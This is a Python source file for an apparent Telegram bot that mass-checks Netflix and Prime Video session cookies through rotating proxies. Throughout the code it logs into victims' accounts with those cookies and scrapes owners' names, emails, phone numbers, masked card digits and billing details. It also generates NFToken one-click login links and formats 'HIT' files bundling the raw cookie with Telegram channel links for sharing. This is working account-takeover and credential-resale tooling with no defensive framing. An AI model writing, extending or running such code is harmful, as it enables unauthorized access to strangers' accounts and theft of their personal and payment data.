        "videoQuality": decode_netflix_value(current_plan.get("videoQuality")),
        "holdStatus": hold_status,
        "emailVerified": format_boolean_label(email_verified),
        "phoneVerified": format_boolean_label(phone_verified_graphql),
        "profiles": ", ".join(profile_names) if profile_names else None,
    }
    if "Card" in payment_typename:
        info["paymentMethodType"] = "CC"
        if payment_display_text:
            info["maskedCard"] = payment_display_text
    elif payment_display_text and payment_logo is None and not re.fullmatch(r"\d{4}", payment_display_text):
        info["paymentMethodType"] = info["paymentMethodType"] or payment_display_text
    return {k: v for k, v in info.items() if v not in (None, "", [], {})}


def extract_info(response_text):
    graphql_info = extract_info_from_graphql_payload(response_text)
    extra_member_patterns = (
        r"assinante\s+extra\s+no\s+plano\s+de\s+outra\s+pessoa",
        r"suscriptor\s+extra\s+en\s+el\s+plan\s+de\s+otra\s+persona",
        r"extra\s+on\s+someone.?else.?s\s+plan",
        r"abbonato\s+extra\s+sul\s+piano\s+di\s+un.?altra\s+persona",
        r"abonn[ée]\s+suppl[ée]mentaire\s+sur\s+le\s+forfait\s+de\s+quelqu.?un\s+d.?autre",
        r"ekstra\s+uye\s+bir\s+baskasinin\s+planinda",
    )
    extra_member_by_text = any(re.search(p, response_text, re.IGNORECASE) for p in extra_member_patterns)
    if has_complete_account_info(graphql_info):
        extracted = dict(graphql_info)
    else:
        extracted = {
            "accountOwnerName": extract_first_match(response_text, [
                r'userInfo"\s*:\s*\{\s*"name"\s*:\s*"([^"]+)"',
                r'"accountOwnerName"\s*:\s*"([^"]+)"',
                r'"name"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'"firstName"\s*:\s*"([^"]+)"']),
            "email": extract_first_match(response_text, [
                r'"emailAddress"\s*:\s*"([^"]+)"',
                r'"email"\s*:\s*"([^"]+)"',
                r'"loginId"\s*:\s*"([^"]+)"']),
            "countryOfSignup": extract_first_match(response_text, [
                r'"currentCountry"\s*:\s*"([^"]+)"',
                r'"countryOfSignup":\s*"([^"]+)"']),
            "memberSince": extract_first_match(response_text, [r'"memberSince":\s*"([^"]+)"']),
            "nextBillingDate": extract_first_match(response_text, [
                r'"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"T]+)T',
                r'"nextBillingDate"\s*:\s*"([^"]+)"',
                r'"nextBilling"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"']),
            "userGuid": extract_first_match(response_text, [r'"userGuid":\s*"([^"]+)"']),
            "showExtraMemberSection": extract_bool_value(response_text, [
                r'"showExtraMemberSection":\s*\{\s*"fieldType":\s*"Boolean",\s*"value":\s*(true|false)',
                r'"showExtraMemberSection"\s*:\s*(true|false)']),
            "membershipStatus": extract_first_match(response_text, [r'"membershipStatus":\s*"([^"]+)"']),
            "maxStreams": extract_first_match(response_text, [
                r'maxStreams\":\{\"fieldType\":\"Numeric\",\"value\":([^,]+),',
                r'"maxStreams"\s*:\s*"?([^",}]+)"?']),
            "localizedPlanName": extract_first_match(response_text, [
                r'"MemberPlan"\s*,\s*"fields"\s*:\s*\{\s*"localizedPlanName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'localizedPlanName\":\{\"fieldType\":\"String\",\"value\":\"([^"]+)"',
                r'"currentPlan"\s*:\s*\{[\s\S]*?"plan"\s*:\s*\{[\s\S]*?"name"\s*:\s*"([^"]+)"',
                r'"nextPlan"\s*:\s*\{[\s\S]*?"plan"\s*:\s*\{[\s\S]*?"name"\s*:\s*"([^"]+)"',
                r'"localizedPlanName"\s*:\s*"([^"]+)"',
                r'"planName"\s*:\s*"([^"]+)"']),
            "planPrice": extract_first_match(response_text, [
                r'"formattedPlanPrice"\s*:\s*"([^"]+)"',
                r'"formattedPrice"\s*:\s*"([^"]+)"',
                r'"planPriceDisplay"\s*:\s*"([^"]+)"',
                r'"displayPrice"\s*:\s*"([^"]+)"',
                r'"planPrice"\s*:\s*\{[\s\S]*?"value"\s*:\s*"([^"]+)"',
                r'"planPrice"\s*:\s*"([^"]+)"']),
            "paymentMethodExists": extract_bool_value(response_text, [
                r'"paymentMethodExists":\s*\{\s*"fieldType":\s*"Boolean",\s*"value":\s*(true|false)',
                r'"paymentMethodExists"\s*:\s*(true|false)']),
            "paymentMethodType": extract_first_match(response_text, [
                r'"paymentMethod"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'"paymentMethod"\s*:\s*"([^"]+)"',
                r'"paymentType"\s*:\s*"([^"]+)"',
                r'"paymentMethodType"\s*:\s*"([^"]+)"']),
            "maskedCard": extract_first_match(response_text, [
                r'"__typename"\s*:\s*"GrowthCardPaymentMethod"[\s\S]*?"displayText"\s*:\s*"([^"]+)"',
                r'"paymentCardDisplayString"\s*:\s*"([^"]+)"',
                r'"paymentMethodLast4"\s*:\s*"([^"]+)"',
                r'"paymentMethodLastFour"\s*:\s*"([^"]+)"',
                r'"lastFour"\s*:\s*"([^"]+)"',
                r'"creditCardLast4"\s*:\s*"([^"]+)"',
                r'"paymentMethodDescription"\s*:\s*"([^"]+)"',
                r'"maskedCard"\s*:\s*"([^"]+)"']),
            "phoneNumber": extract_first_match(response_text, [
                r'"phoneNumberDigits"\s*:\s*\{[\s\S]*?"value"\s*:\s*"([^"]+)"',
                r'"phoneNumber"\s*:\s*"([^"]+)"',
                r'"mobilePhone"\s*:\s*"([^"]+)"']),
            "phoneVerified": extract_bool_value(response_text, [
                r'"phoneVerified"\s*:\s*(true|false)',
                r'"isPhoneVerified"\s*:\s*(true|false)']),
            "videoQuality": extract_first_match(response_text, [
                r'videoQuality"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'"videoQuality"\s*:\s*"([^"]+)"',
                r'"quality"\s*:\s*"([^"]+)"']),
            "holdStatus": extract_bool_value(response_text, [
                r'"holdStatus"\s*:\s*(true|false)',
                r'"holdStatus"\s*:\s*\{\s*"fieldType"\s*:\s*"Boolean"\s*,\s*"value"\s*:\s*(true|false)',
                r'"isUserOnHold"\s*:\s*(true|false)',
                r'"isOnHold"\s*:\s*(true|false)',
                r'"pastDue"\s*:\s*(true|false)',
                r'"isPastDue"\s*:\s*(true|false)']),
            "emailVerified": extract_bool_value(response_text, [
                r'"emailVerified"\s*:\s*(true|false)',
                r'"isEmailVerified"\s*:\s*(true|false)',
                r'"emailAddressVerified"\s*:\s*(true|false)']),
            "profiles": extract_profile_names(response_text),
        }
        extracted = merge_info(graphql_info, extracted)
    for key in ("paymentMethodType", "paymentMethodExists", "maskedCard", "holdStatus",
                "emailVerified", "phoneNumber", "countryOfSignup", "membershipStatus",
                "localizedPlanName"):
        extracted.setdefault(key, None)
    if extra_member_by_text:
        extracted["isExtraMemberAccount"] = "Yes"
    if extracted["localizedPlanName"]:
        extracted["localizedPlanName"] = extracted["localizedPlanName"].replace(
            "miembro u00A0extra", "(Extra Member)")
    if not extracted["paymentMethodType"]:
        extracted["paymentMethodType"] = extracted["paymentMethodExists"]
    if extracted["maskedCard"] and re.fullmatch(r"\d{4}", extracted["maskedCard"]):
        if extracted.get("paymentMethodType") in {None, "", "Yes"}:
            extracted["paymentMethodType"] = "CC"
    if extracted["holdStatus"] is None:
        status_key = normalize_plan_key(extracted.get("membershipStatus"))
        if status_key == "current_member":
            extracted["holdStatus"] = "No"
        elif any(t in status_key for t in ("hold", "past_due", "payment_retry", "paused", "suspend")):
            extracted["holdStatus"] = "Yes"
    if extracted["emailVerified"] is None and extracted.get("email"):
        extracted["emailVerified"] = "Yes"
    extracted["phoneDisplay"] = normalize_phone_number(extracted.get("phoneNumber"),
                                                       extracted.get("countryOfSignup"))
    profiles = extracted.get("profiles")
    if profiles:
        extracted["profileCount"] = len([n for n in profiles.split(", ") if n])
        extracted["profilesDisplay"] = profiles
    else:
        extracted["profileCount"] = None
        extracted["profilesDisplay"] = None
    return extracted


def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    simplified = unicodedata.normalize("NFKD", plan_name)
    simplified = "".join(ch for ch in simplified if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", simplified.lower(), flags=re.UNICODE).strip("_") or "unknown"


def format_plan_label(plan_key):
    if not plan_key:
        return "Unknown"
    label = plan_key.replace("_", " ").strip()
    return label.title() if label else "Unknown"


def get_canonical_output_label(plan_key):
    return {
        "premium": "Premium",
        "standard_with_ads": "Standard With Ads",
        "standard": "Standard",
        "basic": "Basic",
        "mobile": "Mobile",
        "extra_member_premium": "Premium (Extra Member)",
        "free": "Free",
        "duplicate": "Duplicate",
        "unknown": "Unknown",
    }.get(plan_key, "Unknown")


def _int_or_none(value):
    cleaned = decode_netflix_value(value)
    if cleaned is None:
        return None
    try:
        return int(str(cleaned).strip())
    except Exception:
        match = re.search(r"\d+", str(cleaned))
        return int(match.group(0)) if match else None


def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value(info.get("localizedPlanName"))
    raw_quality = decode_netflix_value(info.get("videoQuality"))
    streams = _int_or_none(info.get("maxStreams"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    normalized = normalize_plan_key(raw_plan) if raw_plan else ""
    if "premium" in normalized:
        return "premium", "Premium"
    if "standard" in normalized and ("ads" in normalized or "anuncios" in normalized
                                     or "pub" in normalized or "werbung" in normalized):
        return "standard_with_ads", "Standard With Ads"
    if "standard" in normalized or "estandar" in normalized or "padrao" in normalized:
        return "standard", "Standard"
    if "basic" in normalized or "basico" in normalized:
        return "basic", "Basic"
    if "mobile" in normalized or "ponsel" in normalized:
        return "mobile", "Mobile"
    if streams is not None:
        quality_norm = normalize_plan_key(raw_quality) if raw_quality else ""
        if streams >= 4 or quality_norm in {"uhd", "ultra_hd", "4k"}:
            return "premium", "Premium"
        if streams >= 2 or quality_norm in {"hd", "full_hd"}:
            return "standard", "Standard"
        if streams == 1:
            return "mobile", "Mobile"
    if raw_plan:
        return normalize_plan_key(raw_plan), raw_plan
    if not is_subscribed:
        return "free", "Free"
    return "unknown", "Unknown"


def is_extra_member_account(info):
    if not isinstance(info, dict):
        return False
    explicit = decode_netflix_value(info.get("isExtraMemberAccount"))
    if explicit:
        if explicit.strip().lower() in {"yes", "true", "1"}:
            return True
        if explicit.strip().lower() in {"no", "false", "0"}:
            return False
    for value in (decode_netflix_value(info.get("localizedPlanName")) or "",
                  decode_netflix_value(info.get("membershipStatus")) or ""):
        if "extra member" in value.lower() or "额外成员" in value or "額外成員" in value:
            return True
    return False


def is_subscribed_account(info):
    return normalize_plan_key((info or {}).get("membershipStatus")) == "current_member" \
        or is_extra_member_account(info)


def is_on_hold_account(info):
    hold_value = format_boolean_label((info or {}).get("holdStatus"))
    if hold_value is not None:
        return hold_value == "Yes"
    status = normalize_plan_key((info or {}).get("membershipStatus"))
    return any(t in status for t in ("hold", "past_due", "payment_retry", "paused", "suspend"))


def derive_output_plan_bucket(info, is_subscribed):
    plan_key, plan_name = derive_plan_info(info, is_subscribed)
    folder_label = get_canonical_output_label(plan_key)
    display_label = plan_name or folder_label
    if is_subscribed and is_extra_member_account(info):
        extra_label = get_canonical_output_label("extra_member_premium")
        return "extra_member_premium", extra_label, extra_label
    return plan_key, folder_label, display_label


def normalize_phone_number(value, country_code=None):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return None
    if str(cleaned).startswith("+"):
        return cleaned
    digits = re.sub(r"\D+", "", str(cleaned))
    if not digits:
        return cleaned
    if (decode_netflix_value(country_code) or "").strip().upper() == "IN" \
            and digits.startswith("0") and len(digits) >= 10:
        return f"+91{digits.lstrip('0')}"
    return cleaned


def country_code_to_flag(country_code):
    raw = (decode_netflix_value(country_code) or "").strip().upper()
    if len(raw) == 2 and raw.isalpha():
        return "".join(chr(127397 + ord(c)) for c in raw)
    return ""


def normalize_output_value(value, unknown_fallback="UNKNOWN", na_when_false=False):
    cleaned = decode_netflix_value(value)
    if cleaned is None or cleaned == "":
        return unknown_fallback
    if str(cleaned).strip().lower() in {"false", "none", "null"}:
        return "N/A" if na_when_false else unknown_fallback
    return cleaned


MONTH_ALIASES = {
    "january": 1, "enero": 1, "janvier": 1, "janeiro": 1, "januari": 1, "gennaio": 1,
    "february": 2, "febrero": 2, "fevrier": 2, "fevereiro": 2, "februari": 2, "febbraio": 2,
    "march": 3, "marzo": 3, "mars": 3, "marco": 3, "maret": 3, "maart": 3, "marzec": 3,
    "april": 4, "abril": 4, "avril": 4, "aprile": 4, "aprilie": 4, "kwiecien": 4,
    "may": 5, "mayo": 5, "mai": 5, "maj": 5, "mei": 5, "maggio": 5, "maja": 5,
    "june": 6, "junio": 6, "juin": 6, "juni": 6, "giugno": 6, "junho": 6, "czerwiec": 6,
    "july": 7, "julio": 7, "juillet": 7, "juli": 7, "luglio": 7, "julho": 7, "lipiec": 7,
    "august": 8, "agosto": 8, "aout": 8, "agustus": 8, "agosto": 8, "sierpien": 8,
    "september": 9, "septiembre": 9, "setembro": 9, "september": 9, "settembre": 9,
    "septembre": 9, "setiembre": 9, "wrzesien": 9,
    "october": 10, "octubre": 10, "outubro": 10, "oktober": 10, "ottobre": 10,
    "pazdziernik": 10,
    "november": 11, "noviembre": 11, "novembro": 11, "novembre": 11, "listopad": 11,
    "december": 12, "diciembre": 12, "dezembro": 12, "dicembre": 12, "decembre": 12,
    "grudzien": 12, "desember": 12,
}


def normalize_calendar_year(year):
    try:
        year = int(year)
    except Exception:
        return None
    return year - 543 if 2400 <= year <= 2700 else year


def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for parser in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f"):
        try:
            return datetime.strptime(cleaned, parser)
        except Exception:
            continue
    try:
        return datetime.fromisoformat(cleaned.replace("Z", "+00:00"))
    except Exception:
        pass
    numeric_parts = [int(p) for p in re.findall(r"\d+", cleaned)]
    if len(numeric_parts) >= 3:
        first, second, third = numeric_parts[:3]
        try:
            if 1900 <= first <= 3000 and 1 <= second <= 12 and 1 <= third <= 31:
                return datetime(first, second, third)
            if 1 <= first <= 31 and 1 <= second <= 12 and 1900 <= third <= 3000:
                return datetime(third, second, first)
        except Exception:
            pass
    simplified = "".join(c for c in unicodedata.normalize("NFKD", cleaned.lower())
                         if not unicodedata.combining(c))
    month = None
    for alias, alias_month in MONTH_ALIASES.items():
        if alias in cleaned.lower() or alias in simplified:
            month = alias_month
            break
    if month is None:
        return None
    year = None
    for number in numeric_parts:
        normalized_year = normalize_calendar_year(number)
        if normalized_year and 1900 <= normalized_year <= 3000:
            year = normalized_year
            break
    if year is None:
        return None
    for number in numeric_parts:
        if 1 <= number <= 31:
            try:
                return datetime(year, month, number)
            except Exception:
                break
    try:
        return datetime(year, month, 1)
    except Exception:
        return None


def format_display_date(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %d, %Y").replace(" 0", " ") if parsed else cleaned


def format_member_since(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %Y") if parsed else cleaned


def format_country_with_flag(country_value, unknown_fallback="UNKNOWN"):
    normalized = normalize_output_value(country_value, unknown_fallback=unknown_fallback)
    flag = country_code_to_flag(normalized)
    return f"{normalized} {flag}" if flag else normalized


def build_account_detail_lines(config, info, is_subscribed, use_emojis=False, include_country_flag=True):
    txt_fields = config.get("txt_fields", {})
    free_hidden = {"member_since", "next_billing", "payment_method", "card", "phone",
                   "quality", "max_streams", "plan_price", "extra_members", "membership_status"}
    _, normalized_plan_label = derive_plan_info(info, is_subscribed)
    rendered_country = (format_country_with_flag(info.get("countryOfSignup"))
                        if include_country_flag else normalize_output_value(info.get("countryOfSignup")))
    values = {
        "name": normalize_output_value(info.get("accountOwnerName")),
        "email": normalize_output_value(info.get("email")),
        "country": rendered_country,
        "plan": normalize_output_value(normalized_plan_label),
        "member_since": format_member_since(info.get("memberSince")),
        "next_billing": format_display_date(info.get("nextBillingDate")),
        "payment_method": normalize_output_value(info.get("paymentMethodType"), na_when_false=True),
        "card": normalize_output_value(info.get("maskedCard"), unknown_fallback="N/A", na_when_false=True),
        "phone": normalize_output_value(info.get("phoneDisplay")),
        "quality": normalize_output_value(info.get("videoQuality")),
        "max_streams": normalize_output_value((info.get("maxStreams") or "").rstrip("}")),
        "plan_price": normalize_output_value(info.get("planPrice"), unknown_fallback="N/A"),
        "hold_status": normalize_output_value(info.get("holdStatus")),
        "extra_members": normalize_output_value(info.get("showExtraMemberSection")),
        "email_verified": normalize_output_value(info.get("emailVerified")),
        "membership_status": normalize_output_value(info.get("membershipStatus")),
        "profiles": normalize_output_value(info.get("profilesDisplay")),
        "user_guid": normalize_output_value(info.get("userGuid")),
    }
    labels = [("name", "Name"), ("email", "Email"), ("country", "Country"),
              ("plan", "Plan"), ("member_since", "Member Since"),
              ("next_billing", "Next Billing"), ("payment_method", "Payment"),
              ("card", "Card"), ("phone", "Phone"), ("quality", "Quality"),
              ("max_streams", "Streams"), ("plan_price", "Price"),
              ("hold_status", "Hold Status"), ("extra_members", "Extra Member"),
              ("email_verified", "Email Verified"), ("membership_status", "Membership Status"),
              ("profiles", "Profiles"), ("user_guid", "User GUID")]
    lines = []
    for key, label in labels:
        if not is_subscribed and key in free_hidden:
            continue
        if key == "card" and str(values.get("payment_method", "")).strip().upper() != "CC":
            continue
        if key == "extra_members" and values.get(key) != "Yes":
            continue
        if key == "hold_status" and values.get(key) not in {"Yes", "No"}:
            continue
        if txt_fields.get(key, True):
            rendered_label = label
            if key == "profiles" and info.get("profileCount"):
                rendered_label = f"Profiles ({info['profileCount']})"
            if use_emojis:
                rendered_label = decorate_notification_label(rendered_label, enabled=True)
            lines.append(f"{rendered_label}: {values[key]}")
    return lines


def build_nftoken_links(token, mode="both"):
    normalized_token = decode_netflix_value(token)
    if not normalized_token or str(mode).lower() == "false":
        return []
    if str(mode).lower() == "pc":
        return [("🖥️ PC Login", f"https://netflix.com/?nftoken={normalized_token}")]
    if str(mode).lower() == "mobile":
        return [("📱 Phone Login", f"https://netflix.com/unsupported?nftoken={normalized_token}")]
    return [
        ("📱 Phone Login", f"https://netflix.com/unsupported?nftoken={normalized_token}"),
        ("🖥️ PC Login", f"https://netflix.com/login?nftoken={normalized_token}"),
        ("📺 TV Login", f"https://netflix.com/tv8?nftoken={normalized_token}"),
    ]


def format_cookie_file(info, cookie_content, config, is_subscribed, nftoken_data=None):
    nftoken_mode = get_nftoken_mode(config)
    txt_emojis = should_add_emojis(config, "txt")
    divider = "-" * 98
    usable = has_usable_nftoken(nftoken_data)
    lines = [f"Telegram:\n. https://t.me/Bouliizz\nhttps://t.me/boulizcloudd\n"
             f"{'HIT' if is_subscribed else 'FREE'} 👇 :", ""]
    lines.extend(build_account_detail_lines(config, info, is_subscribed,
                                            use_emojis=txt_emojis, include_country_flag=False))
    if is_subscribed and nftoken_mode != "false" and usable:
        lines += ["", divider, "", "NFToken DETAILS :👇", "",
                  f"NFToken: {nftoken_data['token']}"]
        for label, link in build_nftoken_links(nftoken_data.get("token"), nftoken_mode):
            lines.append(f"{label}: {link}")
        if nftoken_data.get("expires_at_utc"):
            lines.append(f"{decorate_notification_label('Valid Till (UTC)', enabled=txt_emojis)}: "
                         f"{nftoken_data['expires_at_utc']}")
    lines += ["", divider, "", "Checker", "Netflix COOKIE :👇", "", cookie_content.strip(), ""]
    return "\n".join(lines)


NOTIFICATION_LABEL_EMOJIS = {
    "Status": "📌", "Name": "👤", "Email": "📧", "Country": "🌍", "Plan": "📦",
    "Member Since": "📅", "Next Billing": "🗓️", "Payment": "💳", "Card": "💳",
    "Phone": "📱", "Quality": "🎞️", "Streams": "📺", "Price": "💰",
    "Hold Status": "⏸️", "Extra Member": "👥", "Email Verified": "✅",
    "Membership Status": "🛡️", "Profiles": "🎭", "User GUID": "🆔",
    "Valid Till": "⏳", "Valid Till (UTC)": "⏳",
}


def decorate_notification_label(label, enabled=True):
    if not enabled:
        return str(label or "")
    normalized = decode_netflix_value(label) or str(label or "").strip()
    if normalized.startswith("Profiles ("):
        normalized = "Profiles"
    emoji = NOTIFICATION_LABEL_EMOJIS.get(normalized)
    return f"{emoji} {label}" if emoji else label


def get_nftoken_mode(config):
    raw_value = config.get("nftoken", False)
    if isinstance(raw_value, bool):
        return "both" if raw_value else "false"
    raw_mode = str(raw_value).strip().lower()
    if raw_mode in {"false", "off", "none", "disabled", "disable", "0"}:
        return "false"
    if raw_mode in {"pc", "desktop", "computer"}:
        return "pc"
    if raw_mode in {"mobile", "phone"}:
        return "mobile"
    return "both"


def get_add_emojis_mode(config):
    raw_value = (config or {}).get("add_emojis", "webhook")
    if isinstance(raw_value, bool):
        return "both" if raw_value else "false"
    raw_mode = str(raw_value).strip().lower()
    if raw_mode in {"false", "off", "none", "disabled", "disable", "0", "no"}:
        return "false"
    if raw_mode in {"txt", "file", "output"}:
        return "txt"
    if raw_mode in {"both", "all", "true", "on", "1"}:
        return "both"
    return "webhook"


def should_add_emojis(config, target):
    mode = get_add_emojis_mode(config)
    normalized = str(target or "").strip().lower()
    if normalized == "txt":
        return mode in {"txt", "both"}
    if normalized in {"webhook", "notifications", "notify", "telegram"}:
        return mode in {"webhook", "both"}
    return False


def get_nftoken_expiry_utc(expires=None):
    normalized = decode_netflix_value(expires)
    if isinstance(normalized, str) and normalized.strip().isdigit():
        normalized = int(normalized.strip())
    if isinstance(normalized, (int, float)):
        try:
            timestamp = int(normalized)
            if len(str(abs(timestamp))) == 13:
                timestamp //= 1000
            return datetime.fromtimestamp(timestamp, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        except Exception:
            pass
    return (datetime.utcnow() + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")


def get_nftoken_expiry_unix(expires_at_utc):
    cleaned = decode_netflix_value(expires_at_utc)
    if not cleaned:
        return None
    try:
        return int(datetime.strptime(cleaned, "%Y-%m-%d %H:%M:%S UTC")
                   .replace(tzinfo=timezone.utc).timestamp())
    except Exception:
        return None


def has_usable_nftoken(nftoken_data):
    if not isinstance(nftoken_data, dict):
        return False
    token = decode_netflix_value(nftoken_data.get("token"))
    if not token:
        return False
    return str(token).strip().lower() not in {"unavailable", "unknown", "none", "null", "false"}


def create_nftoken(cookie_dict, attempts=1):
    netflix_id = decode_netflix_value(cookie_dict.get("NetflixId"))
    if not netflix_id:
        return None, "Missing required cookies for NFToken"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    try:
        attempts = max(1, int(attempts))
    except Exception:
        attempts = 1
    last_error = "NFToken API error"
    for _ in range(attempts):
        try:
            response = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS,
                                    headers=headers, timeout=30, verify=False)
            if response.status_code != 200:
                last_error = str(response.status_code)
                continue
            data = response.json()
            token_data = (((data.get("value") or {}).get("account") or {})
                          .get("token") or {}).get("default") or {}
            token = decode_netflix_value(token_data.get("token"))
            if token:
                return {"token": token,
                        "expires_at_utc": get_nftoken_expiry_utc(token_data.get("expires"))}, None
            last_error = "Token missing in response"
        except requests.exceptions.Timeout:
            last_error = "timeout"
        except Exception:
            last_error = "NFToken API error"
    return None, last_error


def get_account_page(session, proxy=None, request_timeout=15, fallback_account_page=False):
    headers = {
        "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                       "AppleWebKit/537.36 (KHTML, like Gecko) "
                       "Chrome/124.0.0.0 Safari/537.36"),
        "Accept-Encoding": "identity",
    }
    response = session.get("https://www.netflix.com/account/membership",
                           headers=headers, proxies=proxy, timeout=request_timeout)
    if response.status_code == 200 and response.text:
        primary_info = extract_info(response.text)
        if not fallback_account_page or has_complete_account_info(primary_info):
            return response.text, response.status_code, primary_info
        fallback_info = None
        try:
            fallback_response = session.get("https://www.netflix.com/YourAccount",
                                            headers=headers, proxies=proxy,
                                            timeout=request_timeout)
            if fallback_response.status_code == 200 and fallback_response.text:
                fallback_info = extract_info(fallback_response.text)
        except Exception:
            fallback_info = None
        return response.text, response.status_code, merge_info(primary_info, fallback_info)
    return response.text, response.status_code, None


def describe_http_error(status_code):
    return {403: "HTTP 403 Forbidden", 429: "HTTP 429 Rate Limited",
            500: "HTTP 500 Server Error", 502: "HTTP 502 Bad Gateway",
            503: "HTTP 503 Service Unavailable", 504: "HTTP 504 Gateway Timeout"
            }.get(status_code, f"HTTP {status_code}")


def get_timestamp_folder():
    return datetime.now().strftime('%Y%m%d_%H%M%S')


def is_active_subscription(info):
    parsed = parse_localized_date(info.get('nextBillingDate'))
    return bool(parsed) and parsed.date() > datetime.now().date()


# ======================================================================
# BOT ENVIRONMENT
# ======================================================================
BOT_TOKEN = (os.environ.get("BOT_TOKEN") or "").strip()
if not BOT_TOKEN:
    print("[FATAL] BOT_TOKEN missing")
    sys.exit(1)

ADMIN_CHAT_IDS = {c.strip() for c in (os.environ.get("ADMIN_CHAT_IDS")
                                      or os.environ.get("ALLOWED_CHAT_IDS") or "")
                  .replace(";", ",").split(",") if c.strip()}

DATA_DIR = (os.environ.get("DATA_DIR") or "/var/data").strip() or "/var/data"
os.makedirs(DATA_DIR, exist_ok=True)
os.chdir(DATA_DIR)
create_base_folders()

ACC_DIR = "accounts"
JOBS_DIR = "jobs"
for _d in (ACC_DIR, JOBS_DIR):
    os.makedirs(_d, exist_ok=True)


def env_int(name, default, floor=1):
    try:
        return max(int(os.environ.get(name, "") or default), floor)
    except ValueError:
        return default


MAX_UPLOAD_MB = env_int("MAX_UPLOAD_MB", 50)
MAX_UPLOAD_BYTES = MAX_UPLOAD_MB * 1024 * 1024
THREADS = env_int("THREADS", 30)
MAX_THREADS = env_int("MAX_THREADS", 200)
ANIM_INTERVAL = float(os.environ.get("ANIM_INTERVAL") or 0.9)
SEEN_TTL_DAYS = env_int("SEEN_TTL_DAYS", 3)
NFTOKEN_TTL_HOURS = env_int("NFTOKEN_TTL_HOURS", 20)

ALLOWED_EXTS = {".txt", ".zip", ".rar"}
SEEN_FILES = {"nf": "seen_nf.txt", "pv": "seen_pv.txt"}
SERVICE_LABEL = {"nf": "Netflix", "pv": "Prime Video"}
SERVICE_ICON = {"nf": "🔴", "pv": "🔵"}
PLAN_ORDER = ["premium", "standard", "standard_with_ads", "basic", "mobile"]
PLAN_LABEL = {"premium": "Premium", "standard": "Standard",
              "standard_with_ads": "Standard with Ads", "basic": "Basic",
              "mobile": "Mobile", "extra_member_premium": "Premium (Extra)",
              "prime": "Prime"}

RUNTIME_CONFIG, _CFG_SRC = load_config()
RUNTIME_CONFIG["display"]["mode"] = "log"
PROXIES = load_proxies()

TELEGRAM_API = "https://api.telegram.org/bot" + BOT_TOKEN
_print_lock = threading.Lock()


def log(msg):
    with _print_lock:
        print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}", flush=True)


_proxy_idx = 0
_proxy_lock = threading.Lock()


def next_proxy():
    global _proxy_idx
    if not PROXIES:
        return None
    with _proxy_lock:
        p = PROXIES[_proxy_idx % len(PROXIES)]
        _proxy_idx += 1
        return p


def esc(value):
    return html.escape(str(value if value is not None else "-"), quote=False)


def mask(value, keep=3):
    value = (value or "").strip()
    if not value:
        return "-"
    if "@" in value:
        user, _, dom = value.partition("@")
        return (user[:keep] + "***@" + dom) if user else value
    return value[:keep] + "***" + value[-2:] if len(value) > keep + 2 else value


def new_job_id():
    return datetime.now().strftime("%Y%m%d_%H%M%S") + "_" + secrets.token_hex(3)


# ----------------------------------------------------------------------
# Prime Video cookie parsing / checking
# ----------------------------------------------------------------------
PV_KEYS = ("at-main", "session-token", "x-main", "at-main-av", "ubid-main")
AMZ_CBL_URL = "https://www.amazon.com/a/code"
AMZ_ACCOUNT_URL = "https://www.amazon.com/gp/video/settings"
PV_HDRS = {"User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                          "Chrome/128.0.0.0 Safari/537.36"),
           "Accept-Language": "en-US,en;q=0.9",
           "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}
PV_TIMEOUT = (8, 14)


def pv_cookies_from_text(text):
    cookies = {}
    for line in text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            name = parts[5].strip()
            if any(k.lower() == name.lower() for k in PV_KEYS):
                cookies[name] = parts[6].strip()
            continue
        for chunk in line.split(";"):
            chunk = chunk.strip()
            if "=" not in chunk:
                continue
            name, _, value = chunk.partition("=")
            name, value = name.strip(), value.strip().strip('"')
            if any(k.lower() == name.lower() for k in PV_KEYS):
                cookies[name] = value
    return cookies


def pv_cookies_to_text(cookies):
    return "; ".join(f"{k}={v}" for k, v in cookies.items())


def check_prime_cookie(cookies):
    if not any(k in cookies for k in ("at-main", "at-main-av", "session-token")):
        return {"status": "bad", "reason": "missing auth cookies", "info": {}}
    header = pv_cookies_to_text(cookies)
    try:
        resp = requests.get(AMZ_CBL_URL, headers={**PV_HDRS, "Cookie": header},
                            allow_redirects=False, timeout=PV_TIMEOUT, verify=False)
    except Exception as exc:
        return {"status": "error", "reason": str(exc)[:110], "info": {}}
    if resp.status_code in (301, 302) and "signin" in (resp.headers.get("Location") or ""):
        return {"status": "bad", "reason": "logged out", "info": {}}
    if resp.status_code != 200:
        return {"status": "error", "reason": f"http {resp.status_code}", "info": {}}

    lc = cookies.get("lc-main-av") or cookies.get("lc-main") or "en_US"
    info = {"country": lc.split("_")[-1].upper() if "_" in lc else "US",
